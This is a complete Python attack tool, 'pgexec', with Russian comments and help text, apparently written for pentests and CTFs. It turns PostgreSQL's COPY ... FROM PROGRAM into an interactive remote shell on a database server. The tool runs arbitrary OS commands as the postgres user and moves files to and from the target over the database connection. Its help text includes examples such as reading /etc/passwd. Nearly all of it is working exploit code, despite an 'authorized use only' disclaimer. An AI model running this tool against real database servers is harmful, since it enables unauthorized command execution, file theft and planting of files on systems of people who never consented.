#!/usr/bin/env python3
"""
pgexec — терминал через PostgreSQL COPY ... FROM PROGRAM.

Запускаешь один раз — получаешь коннект и работаешь как по SSH:

    ./pgexec.py -h 10.10.10.5 -U postgres -W

Дальше обычные команды ОС. Выход: Ctrl+D или exit.

Команды выполняются на сервере БД от ОС-пользователя PostgreSQL (обычно postgres),
вывод читается обратно по тому же соединению — reverse-shell не нужен.

Использовать ТОЛЬКО на разрешённых пентестах / CTF.
"""

import argparse
import base64
import getpass
import os
import pathlib
import random
import re
import shlex
import string
import subprocess
import sys

try:
    import readline  # история и редактирование строки
except ImportError:
    readline = None

try:
    import psycopg2
    from psycopg2 import sql
except ImportError:
    sys.exit("[!] Не найден psycopg2. Установите: pip3 install psycopg2-binary")

VERSION = "2.4.0"
HISTORY_FILE = pathlib.Path.home() / ".pgexec_history"


class C:
    reset = "\x1b[0m"
    red = "\x1b[31m"
    green = "\x1b[32m"
    yellow = "\x1b[33m"
    cyan = "\x1b[36m"
    dim = "\x1b[2m"


USE_COLOR = True


def color(text, code):
    if not USE_COLOR:
        return text
    return code + text + C.reset


def ok(s):
    return color(s, C.green)


def warn(s):
    return color(s, C.yellow)


def err(s):
    return color(s, C.red)


def info(s):
    return color(s, C.cyan)


def dim(s):
    return color(s, C.dim)


# --- helpers -----------------------------------------------------------------
def random_table():
    return "pg_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def shell_quote(s):
    """Заключить строку в одинарные кавычки для sh, экранируя внутренние '."""
    return "'" + s.replace("'", "'\\''") + "'"


def build_command(command, timeout, merge_stderr):
    # base64-кодируем вывод, чтобы COPY не ломался на табах/переводах строк;
    # base64 завершается с кодом 0 независимо от результата самой команды.
    if merge_stderr:
        cmd = "(%s) 2>&1 | base64" % command
    else:
        cmd = "(%s) | base64" % command
    if timeout and timeout > 0:
        cmd = "timeout %d sh -c %s" % (int(timeout), shell_quote(cmd))
    return cmd


def build_prefix(cwd, env):
    """cd + export перед командой, чтобы эмулировать состояние терминала."""
    parts = []
    if cwd:
        parts.append("cd " + shell_quote(cwd))
    for k, v in env.items():
        parts.append("export %s=%s" % (k, shell_quote(v)))
    if not parts:
        return ""
    return " && ".join(parts) + " && "


# --- подключение -------------------------------------------------------------
def connect(host, port, user, password, dbname, sslmode, connect_timeout, dsn=None):
    kwargs = {}
    if connect_timeout:
        kwargs["connect_timeout"] = connect_timeout
    if password is not None:
        kwargs["password"] = password
    if dsn:
        conn = psycopg2.connect(dsn, **kwargs)
    else:
        if host is not None:
            kwargs["host"] = host
        if port is not None:
            kwargs["port"] = port
        if user is not None:
            kwargs["user"] = user
        if dbname is not None:
            kwargs["dbname"] = dbname
        if sslmode is not None:
            kwargs["sslmode"] = sslmode
        conn = psycopg2.connect(**kwargs)
    # DDL/команды должны коммититься сразу, иначе сессии мешают друг другу
    conn.autocommit = True
    return conn


def conn_summary(conn):
    d = conn.get_dsn_parameters()
    user = d.get("user") or "?"
    host = d.get("host") or "?"
    port = d.get("port") or "?"
    db = d.get("dbname") or "?"
    return user, host, port, db


# --- работа с БД -------------------------------------------------------------
def ensure_table(conn, table):
    cur = conn.cursor()
    try:
        cur.execute(sql.SQL("DROP TABLE IF EXISTS {}").format(sql.Identifier(table)))
        cur.execute(
            sql.SQL("CREATE TABLE {} (id serial primary key, output text)").format(
                sql.Identifier(table)
            )
        )
    finally:
        cur.close()


def _exec_copy(conn, table, program_cmd):
    """Выполнить COPY ... FROM PROGRAM и вернуть stdout (декодируя base64)."""
    cur = conn.cursor()
    try:
        # очищаем таблицу, чтобы не копился вывод предыдущих команд
        cur.execute(sql.SQL("TRUNCATE {}").format(sql.Identifier(table)))
        cur.execute(
            sql.SQL("COPY {} (output) FROM PROGRAM {}").format(
                sql.Identifier(table), sql.Literal(program_cmd)
            )
        )
        cur.execute(
            sql.SQL("SELECT output FROM {} ORDER BY id").format(sql.Identifier(table))
        )
        rows = cur.fetchall()
    finally:
        cur.close()
    b64 = "".join(r[0] for r in rows)
    try:
        data = base64.b64decode(b64)
    except Exception:
        data = b64.encode("utf-8", "replace")
    return data.decode("utf-8", "replace")


def run_command(conn, table, command, timeout=0, merge_stderr=True):
    cmd = build_command(command, timeout, merge_stderr)
    return _exec_copy(conn, table, cmd)


def change_dir(conn, table, raw_path):
    """cd на сервере; возвращает новый cwd или None при ошибке."""
    if raw_path:
        inner = "cd %s 2>/dev/null && pwd" % raw_path
    else:
        inner = "cd 2>/dev/null && pwd"
    cmd = "(%s) 2>&1 | base64" % inner
    out = _exec_copy(conn, table, cmd).strip()
    if not out:
        return None
    return out.splitlines()[-1].strip()


def download_file(conn, table, remote_path, local_path):
    """Скачать файл с удалённого узла через base64 (target -> local)."""
    q = shell_quote(remote_path)
    cmd = "(test -r %s && base64 %s) || echo __PGEXEC_DOWNLOAD_ERR__" % (q, q)
    out = run_command(conn, table, cmd)
    if out.strip() == "__PGEXEC_DOWNLOAD_ERR__":
        return False, "не удалось прочитать файл (нет прав или не существует): %s" % remote_path
    try:
        data = base64.b64decode(out)
    except Exception as e:
        return False, "ошибка декодирования base64: %s" % e
    try:
        with open(local_path, "wb") as f:
            f.write(data)
    except Exception as e:
        return False, "не удалось сохранить локально: %s" % e
    return True, "сохранено: %s (%d байт)" % (local_path, len(data))


def upload_file(conn, table, local_path, remote_path):
    """Загрузить локальный файл на удалённый узел (local -> target)."""
    if not os.path.isfile(local_path):
        return False, "локальный файл не найден: %s" % local_path
    try:
        data = pathlib.Path(local_path).read_bytes()
    except Exception as e:
        return False, "не удалось прочитать локальный файл: %s" % e

    b64 = base64.b64encode(data).decode("ascii")
    up_table = table + "_up"
    cur = conn.cursor()
    try:
        cur.execute(sql.SQL("DROP TABLE IF EXISTS {}").format(sql.Identifier(up_table)))
        cur.execute(sql.SQL("CREATE TABLE {} (id serial primary key, data text)").format(sql.Identifier(up_table)))

        chunks = [b64[i:i + 4096] for i in range(0, len(b64), 4096)] or [""]
        insert_sql = sql.SQL("INSERT INTO {} (data) VALUES (%s)").format(
            sql.Identifier(up_table)
        ).as_string(conn)
        cur.executemany(insert_sql, [(c,) for c in chunks])

        write_cmd = "base64 -d > " + shell_quote(remote_path)
        try:
            cur.execute(
                sql.SQL("COPY (SELECT data FROM {} ORDER BY id) TO PROGRAM {}").format(
                    sql.Identifier(up_table), sql.Literal(write_cmd)
                )
            )
        except psycopg2.Error:
            return False, "не удалось записать файл (нет прав или каталог не существует): %s" % remote_path
    except psycopg2.Error as e:
        return False, str(e).strip()
    finally:
        try:
            cur.execute(sql.SQL("DROP TABLE IF EXISTS {}").format(sql.Identifier(up_table)))
        except Exception:
            pass
        cur.close()
    return True, "загружено: %s (%d байт)" % (remote_path, len(data))


def print_exec_error(e):
    msg = str(e)
    print(err("[-] Ошибка: ") + msg, file=sys.stderr)
    low = msg.lower()
    if "permission denied" in low or "must be superuser" in low or "pg_execute_server_program" in low:
        print(
            warn("[!] Похоже, у роли нет права pg_execute_server_program / суперюзера."),
            file=sys.stderr,
        )
    if "program" in low:
        print(
            dim("[i] COPY ... FROM PROGRAM доступен с PostgreSQL 9.3+; на 11+ нужно право pg_execute_server_program."),
            file=sys.stderr,
        )
    if "127" in low or "command not found" in low:
        print(
            warn("[!] Похоже, на сервере нет base64 (нужны coreutils: base64)."),
            file=sys.stderr,
        )


# --- баннер / help -----------------------------------------------------------
def banner(conn, table):
    user, host, port, db = conn_summary(conn)
    print(dim("=" * 60))
    print(info("pgexec") + dim(f" v{VERSION} — терминал через PostgreSQL COPY FROM PROGRAM"))
    print(dim("  host: ") + f"{host}:{port}" + dim("  db: ") + f"{db}" + dim("  user: ") + f"{user}")
    print(dim("  table: ") + f"{table}")
    print(dim("  выход: exit / Ctrl+D"))
    print(dim("=" * 60))


def print_help():
    print(
        """
Команды выполняются как в терминале. Встроенные:

  cd [dir]              сменить каталог на удалённом узле (состояние сохраняется)
  pwd                   показать текущий каталог
  export NAME=VALUE     задать переменную окружения для последующих команд
  unset NAME            удалить переменную окружения
  upload <local> <rem>  загрузить файл на удалённый узел (local -> target)
  download <rem> [loc]  скачать файл с удалённого узла (target -> local)
  !<cmd>                выполнить команду ЛОКАЛЬНО на своей машине (Kali)
  clear                 очистить экран терминала
  recreate              пересоздать временную таблицу
  reconnect             переподключиться к БД
  timeout <сек>|off     лимит на выполнение (GNU timeout), напр. timeout 30
  table <имя>           сменить имя временной таблицы
  stderr on|off         подмешивать stderr к выводу (по умолчанию on)
  help / ?              эта справка
  exit / quit / \\q     выход (также Ctrl+D)

Всё остальное выполняется как команда ОС через COPY ... FROM PROGRAM.

Примеры:
  id; whoami; uname -a
  cd /tmp
  cd /var/log && ls -la
  export TEST=123
  cat /etc/passwd | head -5
  !ls -la
"""
    )


# --- режимы ------------------------------------------------------------------
def run_check(conn_args, table, timeout, stderr_separate):
    try:
        conn = connect(**conn_args)
    except psycopg2.Error as e:
        print(err("[-] Не удалось подключиться: ") + str(e), file=sys.stderr)
        return 2

    user, host, port, db = conn_summary(conn)
    print(info("[*] Подключено: ") + f"{user}@{host}:{port}/{db}")
    try:
        ensure_table(conn, table)
        out = run_command(conn, table, "id", timeout, not stderr_separate)
        print(ok("[+] COPY FROM PROGRAM работает, вывод команды 'id':"))
        print(out or dim("(пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        try:
            conn.close()
        except Exception:
            pass


def run_one_shot(conn_args, table, command, timeout, stderr_separate):
    conn = connect(**conn_args)
    try:
        ensure_table(conn, table)
        out = run_command(conn, table, command, timeout, not stderr_separate)
        if out:
            print(out)
        else:
            print(dim("[+] (пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        conn.close()


def run_upload_file(conn_args, table, local, remote):
    conn = connect(**conn_args)
    try:
        ensure_table(conn, table)
        ok_flag, msg = upload_file(conn, table, local, remote)
    finally:
        conn.close()
    print(ok(msg) if ok_flag else err(msg))
    return 0 if ok_flag else 1


def run_download_file(conn_args, table, remote, local):
    conn = connect(**conn_args)
    try:
        ensure_table(conn, table)
        ok_flag, msg = download_file(conn, table, remote, local)
    finally:
        conn.close()
    print(ok(msg) if ok_flag else err(msg))
    return 0 if ok_flag else 1


def run_interactive(conn_args, table, timeout, stderr_separate, no_banner):
    conn = connect(**conn_args)
    user, host, port, db = conn_summary(conn)

    cwd = None
    env = {}
    merge_stderr = not stderr_separate

    if not no_banner:
        banner(conn, table)
    ensure_table(conn, table)

    # стартовый каталог — домашний каталог пользователя postgres
    try:
        cwd = change_dir(conn, table, "")
    except psycopg2.Error:
        cwd = None

    # история команд
    try:
        if readline:
            readline.read_history_file(str(HISTORY_FILE))
            readline.set_history_length(1000)
    except Exception:
        pass

    while True:
        path = cwd or "?"
        prompt = color(f"{user}@{host}:{path}$ ", C.cyan)
        try:
            line = input(prompt)
        except EOFError:
            print()
            break
        except KeyboardInterrupt:
            print()
            continue

        line = line.strip()
        if not line:
            continue

        parts = line.split(None, 1)
        verb = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if verb in ("exit", "quit", "\\q"):
            break
        if verb in ("help", "?"):
            print_help()
            continue
        if verb == "clear":
            os.system("clear" if os.name != "nt" else "cls")
            continue
        if verb == "recreate":
            try:
                ensure_table(conn, table)
                print(ok(f"[+] таблица {table} пересоздана"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "reconnect":
            try:
                conn.close()
            except Exception:
                pass
            try:
                conn = connect(**conn_args)
                ensure_table(conn, table)
                print(ok("[+] подключение пересоздано"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "timeout":
            if arg.strip().lower() in ("", "off", "0"):
                timeout = 0
                print(info("[i] timeout выключен"))
            else:
                try:
                    timeout = int(arg)
                    print(info(f"[i] timeout = {timeout}с"))
                except ValueError:
                    print(err("[-] timeout <сек>|off"))
            continue
        if verb == "table":
            if arg.strip():
                table = arg.strip()
            try:
                ensure_table(conn, table)
                print(ok(f"[+] используется таблица {table}"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "stderr":
            v = arg.strip().lower()
            if v in ("on", "1", "yes"):
                merge_stderr = True
            elif v in ("off", "0", "no"):
                merge_stderr = False
            else:
                print(err("[-] stderr on|off"))
                continue
            print(info(f"[i] stderr -> stdout: {merge_stderr}"))
            continue

        # cd — поддержка смены каталога с сохранением состояния
        if verb == "cd":
            target = arg.strip()
            try:
                if not target:
                    new = change_dir(conn, table, "")
                    if new is None:
                        print(err("[-] cd: не удалось сменить каталог"))
                    else:
                        cwd = new
                    continue

                if "&&" in target:
                    left, _, right = target.partition("&&")
                    new = change_dir(conn, table, left.strip())
                    if new is None:
                        print(err(f"[-] cd: не удалось сменить каталог: {left.strip()}"))
                        continue
                    cwd = new
                    out = run_command(
                        conn, table,
                        build_prefix(cwd, env) + right.strip(),
                        timeout, merge_stderr,
                    )
                    print(out or dim("(пустой вывод)"))
                    continue

                new = change_dir(conn, table, target)
                if new is None:
                    print(err(f"[-] cd: не удалось сменить каталог: {target}"))
                else:
                    cwd = new
            except psycopg2.Error as e:
                print_exec_error(e)
            continue

        if verb == "pwd":
            print(cwd or dim("(неизвестно)"))
            continue

        if verb == "export":
            expr = arg.strip()
            if not expr:
                if env:
                    print("\n".join("%s=%s" % (k, v) for k, v in env.items()))
                else:
                    print(dim("(переменные окружения не заданы)"))
                continue
            if "=" in expr:
                name, _, value = expr.partition("=")
                name = name.strip()
                if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name):
                    print(err("[-] export: некорректное имя переменной"))
                    continue
                env[name] = value.strip().strip("'\"")
                print(info(f"[i] export {name}"))
            else:
                name = expr.strip()
                if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", name):
                    print(err("[-] export: некорректное имя переменной"))
                    continue
                env[name] = ""
                print(info(f"[i] export {name}"))
            continue

        if verb == "unset":
            name = arg.strip()
            if name in env:
                env.pop(name)
                print(info(f"[i] unset {name}"))
            continue

        # загрузка/скачивание файлов
        if verb == "upload":
            try:
                toks = shlex.split(arg)
            except ValueError as e:
                print(err(f"[-] upload: {e}"))
                continue
            if len(toks) != 2:
                print(err("[-] upload <локальный_файл> <удалённый_путь>"))
                continue
            try:
                ok_flag, msg = upload_file(conn, table, toks[0], toks[1])
            except psycopg2.Error as e:
                print_exec_error(e)
                continue
            print(ok(msg) if ok_flag else err(msg))
            continue

        if verb == "download":
            try:
                toks = shlex.split(arg)
            except ValueError as e:
                print(err(f"[-] download: {e}"))
                continue
            if len(toks) < 1 or len(toks) > 2:
                print(err("[-] download <удалённый_путь> [локальный_путь]"))
                continue
            remote = toks[0]
            local = toks[1] if len(toks) == 2 else os.path.basename(remote.rstrip("/"))
            try:
                ok_flag, msg = download_file(conn, table, remote, local)
            except psycopg2.Error as e:
                print_exec_error(e)
                continue
            print(ok(msg) if ok_flag else err(msg))
            continue

        # локальная команда на своей машине
        if verb.startswith("!"):
            local_cmd = line[1:].strip()
            if not local_cmd:
                print(dim("[i] !<cmd> — выполнить команду локально (на Kali)"))
                continue
            subprocess.run(local_cmd, shell=True)
            continue

        # обычная команда на удалённом узле
        try:
            out = run_command(
                conn, table,
                build_prefix(cwd, env) + line,
                timeout, merge_stderr,
            )
        except psycopg2.Error as e:
            print_exec_error(e)
            continue

        if out:
            print(out)
        else:
            print(dim("(пустой вывод)"))

    try:
        if readline:
            readline.write_history_file(str(HISTORY_FILE))
    except Exception:
        pass

    conn.close()
    return 0


# --- main --------------------------------------------------------------------
def main():
    global USE_COLOR

    p = argparse.ArgumentParser(
        add_help=False,
        description="Терминал через PostgreSQL COPY FROM PROGRAM (authorized pentest only)",
        epilog="Примеры:\n"
        "  %(prog)s -h 10.10.10.5 -U postgres -W        # интерактивный терминал\n"
        "  %(prog)s -h 10.10.10.5 -U postgres -W -c 'id; uname -a'\n"
        "  %(prog)s 'postgresql://u:p@10.10.10.5:5432/postgres'\n"
        "  %(prog)s -h 10.10.10.5 -U postgres -W --check\n",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("dsn", nargs="?", help="строка подключения postgresql://user:pass@host:port/db")
    p.add_argument("-h", "--host", default=None, help="хост PostgreSQL")
    p.add_argument("-p", "--port", type=int, default=None, help="порт (по умолчанию 5432)")
    p.add_argument("-U", "--user", default=None, help="пользователь БД")
    p.add_argument("-W", "--password", nargs="?", const="__PROMPT__", default=None,
                   help="пароль; без значения — спросить интерактивно (можно через PGPASSWORD/.pgpass)")
    p.add_argument("-d", "--dbname", default=None, help="имя БД (по умолчанию postgres)")
    p.add_argument("--sslmode", default=None, help="sslmode (по умолчанию prefer)")
    p.add_argument("--connect-timeout", type=int, default=10, help="таймаут подключения, сек (по умолчанию 10)")
    p.add_argument("-c", "--command", help="выполнить одну команду и выйти")
    p.add_argument("--upload", nargs=2, metavar=("LOCAL", "REMOTE"), help="загрузить локальный файл на узел")
    p.add_argument("--download", nargs="+", metavar=("REMOTE", "LOCAL"), help="скачать файл с узла (LOCAL опционально)")
    p.add_argument("-t", "--table", default=None, help="имя временной таблицы (по умолчанию генерируется уникальное)")
    p.add_argument("--timeout", type=int, default=0, help="обернуть команду в GNU timeout <сек>")
    p.add_argument("--stderr-separate", action="store_true", help="не подмешивать stderr к stdout")
    p.add_argument("--check", action="store_true", help="проверить подключение и право, затем выйти")
    p.add_argument("--no-banner", action="store_true", help="не печатать баннер")
    p.add_argument("--no-color", action="store_true", help="отключить цвета")
    p.add_argument("--help", action="help", help="показать эту справку")
    args = p.parse_args()

    USE_COLOR = not args.no_color

    # у каждой сессии своя уникальная таблица, чтобы операторы не мешали друг другу;
    # при необходимости можно задать явное имя через -t/--table
    if not args.table:
        args.table = random_table()

    password = args.password
    if password == "__PROMPT__":
        password = getpass.getpass("Password: ")

    conn_args = {
        "host": args.host if args.host is not None else os.environ.get("PGHOST", "127.0.0.1"),
        "port": args.port if args.port is not None else 5432,
        "user": args.user,
        "password": password,
        "dbname": args.dbname if args.dbname is not None else "postgres",
        "sslmode": args.sslmode if args.sslmode is not None else "prefer",
        "connect_timeout": args.connect_timeout,
        "dsn": args.dsn,
    }

    try:
        if args.check:
            return run_check(conn_args, args.table, args.timeout, args.stderr_separate)
        if args.upload:
            return run_upload_file(conn_args, args.table, args.upload[0], args.upload[1])
        if args.download:
            remote = args.download[0]
            local = args.download[1] if len(args.download) > 1 else os.path.basename(remote.rstrip("/"))
            return run_download_file(conn_args, args.table, remote, local)
        if args.command:
            return run_one_shot(conn_args, args.table, args.command, args.timeout, args.stderr_separate)
        return run_interactive(conn_args, args.table, args.timeout, args.stderr_separate, args.no_banner)
    except psycopg2.OperationalError as e:
        print(err("[-] Ошибка подключения: ") + str(e), file=sys.stderr)
        return 2
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
